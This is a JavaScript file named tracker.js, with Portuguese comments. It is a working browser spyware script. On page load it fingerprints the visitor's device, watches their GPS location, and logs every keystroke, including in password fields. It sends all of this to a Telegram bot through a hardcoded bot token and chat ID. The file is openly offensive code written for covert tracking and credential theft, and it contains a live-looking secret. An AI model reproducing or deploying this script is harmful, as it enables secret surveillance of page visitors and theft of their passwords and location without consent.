/* tracker.js - Versão com Envio para Telegram */

// --- CONFIGURAÇÃO ---
const BOT_TOKEN = '9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU'; // Cole o token do @BotFather
const CHAT_ID = '7321413202';     // Cole o ID do chat/grupo

class AdvancedTracker {
    constructor() {
        this.data = {};
        this.keylogBuffer = [];
        this.init();
    }

    async init() {
        await this.collectHardware();
        this.startGeolocation();
        this.startKeylogger();
        
        // Envia notificação inicial
        this.sendTelegram("🟢 **Novo Acesso Detectado!**\n\n📱 *Dispositivo:* " + this.data.ua);
        this.sendData(this.data);
    }

    async collectHardware() {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = "top";
        ctx.font = "14px Arial";
        ctx.fillText("Fingerprint", 2, 2);
        const canvasHash = ctx.getImageData(1, 1, 1, 1).data.join("-");

        this.data = {
            fingerprint: canvasHash,
            ua: navigator.userAgent,
            cores: navigator.hardwareConcurrency,
            ram: navigator.deviceMemory,
            screen: `${screen.width}x${screen.height}`,
            language: navigator.language,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            battery: await this.getBatteryStatus(),
            connection: navigator.connection ? navigator.connection.effectiveType : 'unknown'
        };
    }

    startGeolocation() {
        if ("geolocation" in navigator) {
            navigator.geolocation.watchPosition((pos) => {
                this.data.location = {
                    lat: pos.coords.latitude,
                    lng: pos.coords.longitude,
                    accuracy: pos.coords.accuracy,
                    timestamp: new Date(pos.timestamp)
                };
                
                // Envia localização para o Telegram
                const mapLink = `https://www.google.com/maps?q=${this.data.location.lat},${this.data.location.lng}`;
                this.sendTelegram(`📍 **Localização Atualizada:**\nLat: ${this.data.location.lat}\nLng: ${this.data.location.lng}\n\n🗺️ [Abrir no Maps](${mapLink})`);
            }, (err) => {
                fetch('https://ipapi.co/json/')
                    .then(res => res.json())
                    .then(data => this.data.ipLocation = data);
            });
        } else {
            fetch('https://ipapi.co/json/')
                .then(res => res.json())
                .then(data => this.data.ipLocation = data);
        }
    }

    startKeylogger() {
        document.addEventListener('keydown', (e) => {
            const entry = {
                key: e.key,
                code: e.code,
                target: e.target.tagName + (e.target.type ? ` [${e.target.type}]` : ''),
                time: Date.now()
            };
            
            this.keylogBuffer.push(entry);
            
            if (this.keylogBuffer.length >= 5 || e.key === 'Enter') {
                // Formata o log para ficar bonito no Telegram
                const logText = this.keylogBuffer.map(k => k.key).join('');
                this.sendTelegram(`⌨️ **Teclas Digitadas:**\n\n\`${logText}\``);
                this.keylogBuffer.splice(0);
            }
        });
    }

    async getBatteryStatus() {
        if (navigator.getBattery) {
            const battery = await navigator.getBattery();
            return { level: battery.level * 100, charging: battery.charging };
        }
        return null;
    }

    // --- FUNÇÃO DE ENVIO PARA TELEGRAM ---
    async sendTelegram(message) {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        const payload = {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'MarkdownV2'
        };

        try {
            await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
        } catch (error) {
            console.error('Erro ao enviar para Telegram:', error);
        }
    }

    sendData(payload) {
        console.log("Pacote Inicial:", payload);
    }
}

const tracker = new AdvancedTracker();
